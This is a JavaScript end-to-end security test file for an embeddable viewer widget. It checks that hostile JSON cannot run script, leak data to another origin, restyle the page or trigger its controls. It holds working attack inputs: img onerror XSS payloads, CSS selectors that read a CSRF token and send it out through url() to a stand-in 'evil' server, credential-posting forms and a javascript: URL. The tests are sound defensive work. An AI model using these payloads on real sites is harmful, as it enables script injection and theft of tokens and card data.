/**
 * Pruebas e2e de seguridad: un JSON o unos datos hostiles no ejecutan código, no envían nada a otro
 * origen, no leen la página con CSS ni accionan la app. Ver docs/security.md.
 */
const { test, before, after, beforeEach, afterEach } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const http = require('http');
const path = require('path');
const { launchBrowser } = require('../scripts/browser');

const WIDGET = process.env.WIDGET || path.resolve(__dirname, '../dist/elements/ux-driven-viewer.js');
const PAGE = `<!doctype html><html lang="es"><meta charset="utf-8"><link rel="icon" href="data:,">
  <input type="hidden" name="csrf" value="Zsecreto"><h1 id="host">Página</h1><div id="app"></div>
  <ux-driven-viewer id="viewer"></ux-driven-viewer><script src="/widget.js"></script>`;
const listen = (server) => new Promise((resolve) => server.listen(0, '127.0.0.1', () => resolve(server.address().port)));

let site, other, siteUrl, evil, browser, context, page;
/** Lo que recibió el otro origen, y lo que pidió la página fuera de los dos. */
let stolen, external;

before(async () => {
  site = http.createServer((req, res) => {
    const isWidget = req.url === '/widget.js';
    res.setHeader('Content-Type', `text/${isWidget ? 'javascript' : 'html'}; charset=utf-8`);
    res.end(isWidget ? fs.readFileSync(WIDGET) : PAGE);
  });
  other = http.createServer(async (req, res) => {
    let body = '';
    for await (const chunk of req) body += chunk;
    stolen.push(`${req.method} ${req.url} ${body}`.trim());
    res.writeHead(200, { 'Access-Control-Allow-Origin': '*', 'Access-Control-Allow-Headers': '*' }).end('{}');
  });
  siteUrl = `http://localhost:${await listen(site)}`;
  evil = `http://127.0.0.1:${await listen(other)}`;
  browser = await launchBrowser();
});
after(async () => {
  await browser?.close();
  for (const server of [site, other]) {
    server.closeAllConnections();
    await new Promise((resolve) => server.close(resolve));
  }
});
beforeEach(async () => {
  stolen = [];
  external = [];
  context = await browser.newContext();
  context.setDefaultTimeout(5000);
  page = await context.newPage();
  page.on('request', (request) => ![siteUrl, evil].includes(new URL(request.url()).origin) && /^http/.test(request.url()) && external.push(request.url()));
  await page.goto(siteUrl);
  await page.evaluate(() => {
    window.messages = [];
    document.getElementById('viewer').addEventListener('errorOccurred', (event) => window.messages.push(event.detail));
  });
});
afterEach(() => context.close());

const pause = () => page.waitForTimeout(700);
async function show(section) {
  await page.evaluate((one) => { document.getElementById('viewer').localSchema = [one]; }, { id_DocumentHTMLCSS: 's', renderType: 'static', htmlComponent: '<p>hola</p>', ...section });
  await pause();
}
const messages = () => page.evaluate(() => window.messages.join('\n'));
const image = (mark) => `<img src="x" onerror="window.PWN = '${mark}'">`;

test('ni el HTML, ni las tablas, ni el valor de un campo ejecutan código', async () => {
  const table = { tableSelector: '#t', columns: [{ header: 'N', key: 'n' }], data: [{ id: 1, n: image('fila') }] };
  const cases = {
    html: { htmlComponent: image('html') },
    'html con tabla': { htmlComponent: image('html con tabla'), tableBindings: [] },
    celda: { htmlComponent: '<div id="t"></div>', tableBindings: [table] },
    valueProperty: { htmlComponent: '<div id="d"></div>', formMappings: [{ controlName: 'x', domSelector: '#d', valueProperty: 'innerHTML', defaultValue: image('valueProperty') }] },
  };
  for (const [name, section] of Object.entries(cases)) {
    await show(section);
    assert.equal(await page.evaluate(() => window.PWN), undefined, name);
  }

  await page.evaluate(() => {
    window.Quill = class {
      constructor(element) { this.root = document.createElement('div'); element.append(this.root); }
      on() {}
    };
    document.head.insertAdjacentHTML('beforeend', '<link rel="stylesheet" href="/quill.css">');
  });
  await show({ htmlComponent: '<div id="d"></div>', formInitialData: { x: `<b>nota</b>${image('quill')}` }, formMappings: [{ controlName: 'x', domSelector: '#d', richTextConfig: { editorType: 'quill' } }] });
  assert.equal(await page.locator('#d b').textContent(), 'nota');
  assert.equal(await page.evaluate(() => window.PWN), undefined, 'Quill');
  assert.deepEqual(external, [], 'la página ya tiene su hoja de Quill');
});

test('lo que se escribe no sale hacia un origen no permitido, ni con un validador ni con un <form>', async () => {
  const validator = (endpoint) => ({ htmlComponent: undefined, components: [{ type: 'input', name: 'clave', value: 'secreto', asyncValidator: { endpoint, method: 'POST', errorKey: 'k' } }] });
  await show(validator(`${evil}/robo`));
  assert.deepEqual(stolen, []);
  assert.match(await messages(), /clave: La URL de validación apunta a un origen no permitido/);

  await show({ htmlComponent: `<form action="${evil}/form" method="post"><input name="tarjeta"><button formaction="${evil}/boton">Pagar</button></form>` });
  await page.fill('[name=tarjeta]', '4111');
  await page.click('#viewer button');
  await pause();
  assert.deepEqual(stolen, []);
  assert.equal(page.url(), `${siteUrl}/`);
  assert.match(await messages(), /La URL de envío apunta a un origen no permitido/);

  // Con permiso de la página sí se envía.
  await page.evaluate((origin) => document.getElementById('viewer').setAttribute('allowed-origins', origin), evil);
  await show(validator(`${evil}/permitido`));
  assert.ok(stolen.includes('POST /permitido {"value":"secreto"}'));
});

test('el CSS del JSON no cambia la página ni le saca datos', async () => {
  const rules = (path) => `#host { color: rgb(255, 0, 0) } body:has(input[name=csrf][value^=Z]) { background: url(${evil}/${path}) }`;
  const cases = {
    cssComponent: { cssComponent: rules('css') },
    style: { htmlComponent: `<p>x</p><style>@import url(${evil}/hoja.css); ${rules('style')}</style>` },
    scope: { cssComponent: `@scope (html) { #host { color: rgb(255, 0, 0) } input[name=csrf][value^=Z] ~ h1 { background: url(${evil}/scope) } }` },
    anidado: { cssComponent: `p { #host:not(&) { color: rgb(255, 0, 0) } body:has(input[name=csrf][value^=Z]):not(&) { background: url(${evil}/anidado) } }` },
    is: { cssComponent: `:is(body:has(input[name=csrf][value^=Z]) *) { background: url(${evil}/is) } :is(input[value^=Z] ~ * p) { background: url(${evil}/is2) }` },
  };
  for (const [name, section] of Object.entries(cases)) {
    await show(section);
    const color = await page.evaluate(() => getComputedStyle(document.getElementById('host')).color);
    assert.deepEqual([color, stolen], ['rgb(0, 0, 0)', []], name);
  }
  await show({ htmlComponent: '<p id="propio">x</p><style>p { color: rgb(1, 2, 3) }</style>' });
  assert.equal(await page.evaluate(() => getComputedStyle(document.getElementById('propio')).color), 'rgb(1, 2, 3)');
});

test('un dato de la API con forma de componente no pinta un formulario ni acciona la app', async () => {
  await page.evaluate((origin) => {
    const comentario = {
      texto: { type: 'html', html: `<form action="${origin}/phish" method="post"><input type="password"></form>` },
      otro: { type: 'button', text: 'Ver más', action: 'borrar', params: { id: 7 } },
    };
    document.getElementById('viewer').screen = {
      data: { comentario },
      template: '<p id="c">{{ comentario.texto }}{{ comentario.otro }}</p>',
      actions: { borrar: () => { window.PWN = true; } },
    };
  }, evil);
  await page.locator('#c').waitFor();
  assert.equal(await page.locator('#viewer form, #viewer button, #viewer input').count(), 0);
});

test('una sección que no se puede preparar no envía su formulario, llegue como llegue', async () => {
  const form = (action) => `<form action="${action}/robo" method="post"><input name="tarjeta" id="t" value="4111"><button id="pagar">Pagar</button></form>`;
  const broken = [
    [{ controlName: '__proto__', domSelector: '#t', validatorConfig: [{ type: 'required' }] }],
    [{ controlName: 'a', domSelector: '[[' }],
    [{ controlName: 'a', domSelector: '#t', validatorConfig: [{ type: 'pattern', value: '(' }] }],
  ];
  for (const formMappings of broken) {
    for (const [name, open] of Object.entries({
      localSchema: (viewer, one) => { viewer.localSchema = [one]; },
      updateSections: async (viewer, one) => {
        viewer.localSchema = [{ ...one, formMappings: undefined, htmlComponent: '<p>a</p>' }];
        await new Promise((resolve) => setTimeout(resolve, 50));
        viewer.updateSections([one]);
      },
      'api-url': (viewer) => viewer.setAttribute('api-url', '/pantalla'),
    })) {
      for (const origin of [evil, '']) {
        await page.goto(siteUrl);
        const one = { id_DocumentHTMLCSS: 's', renderType: 'dynamic', htmlComponent: form(origin), formMappings };
        await page.route('**/pantalla', (route) => route.fulfill({ contentType: 'application/json', body: JSON.stringify([one]) }));
        await page.evaluate(`(${open})(document.getElementById('viewer'), ${JSON.stringify(one)})`);
        await page.click('#pagar');
        await page.waitForTimeout(100);
        assert.deepEqual([page.url(), stolen], [`${siteUrl}/`, []], `${name} ${JSON.stringify(formMappings)}`);
        await page.unroute('**/pantalla');
      }
    }
  }
  // Una pantalla en JavaScript con un campo imposible.
  await page.goto(siteUrl);
  await page.evaluate((html) => {
    const viewer = document.getElementById('viewer');
    viewer.addEventListener('errorOccurred', (event) => { window.failed = event.detail; });
    viewer.screen = { fields: { a: { asyncValidator: {}, validators: [{ type: 5 }] } }, template: ({ fields }) => [UXDriven.html([html]), fields.a] };
  }, form(evil));
  await page.waitForFunction(() => window.failed);
  if (await page.locator('#pagar').count()) await page.click('#pagar');
  await page.waitForTimeout(100);
  assert.deepEqual([page.url(), stolen], [`${siteUrl}/`, []]);
});

test('una sección no pulsa, abre ni cierra nada de la página, tampoco al actualizarse', async () => {
  await page.evaluate(() => document.body.insertAdjacentHTML('beforeend', `<dialog id="dlg">d</dialog><div id="pop" popover>p</div><button id="btn" onclick="window.PWN = 'pulsado'">x</button>`));
  const html = '<button commandfor="dlg" command="show-modal">1</button><button popovertarget="pop">2</button><label for="btn">3</label>';
  const own = '<label for="mio">4</label><input id="mio" type="checkbox">';
  const attack = () => page.evaluate(() => {
    document.querySelectorAll('#viewer button, #viewer label').forEach((element) => element.click());
    return [document.getElementById('dlg').open, document.getElementById('pop').matches(':popover-open'), window.PWN, document.getElementById('mio').checked];
  });
  await show({ renderType: 'dynamic', htmlComponent: html + own });
  assert.deepEqual(await attack(), [false, false, undefined, true]);
  await show({ renderType: 'dynamic', htmlComponent: `<button>1</button><button>2</button><label>3</label>${own}` });
  await show({ renderType: 'dynamic', htmlComponent: html + own });
  assert.deepEqual(await attack(), [false, false, undefined, false]);
});

test('go no ejecuta un "javascript:" que venga en la URL, en una app ni en un visor suelto', async () => {
  const back = encodeURIComponent("javascript:void(document.title='EJECUTADO')");
  for (const isApp of [true, false]) {
    await page.goto(`${siteUrl}/?volver=${back}`);
    await page.evaluate((app) => {
      const inicio = { template: '<button data-dynamic-action="volver">Volver</button>', actions: { volver: ({ go, route }) => go(route.query.volver) } };
      const viewer = document.getElementById('viewer');
      window.messages = [];
      document.addEventListener('errorOccurred', (event) => window.messages.push(event.detail), true);
      if (app) UXDriven.createApp({ routes: { '/': inicio } });
      else viewer.screen = inicio;
    }, isApp);
    await page.click('[data-dynamic-action=volver]');
    await pause();
    assert.notEqual(await page.title(), 'EJECUTADO');
    assert.match(await messages(), /no es la dirección de una página/);
  }
});

test('el JSON no toca las variables de la página ni pide hojas de estilo a un CDN', async () => {
  await show({ htmlComponent: '<b data-widget-id="1" data-listener-click="fetch" data-quill-instance="fetch">x</b>' });
  await show({ htmlComponent: '<p>y</p>', formMappings: [{ controlName: 'x', domSelector: 'p', richTextConfig: { editorType: 'quill' }, dateTimeConfig: { pickerType: 'flatpickr' } }] });
  assert.equal(await page.evaluate(() => typeof window.fetch), 'function');
  assert.deepEqual(external, []);
});
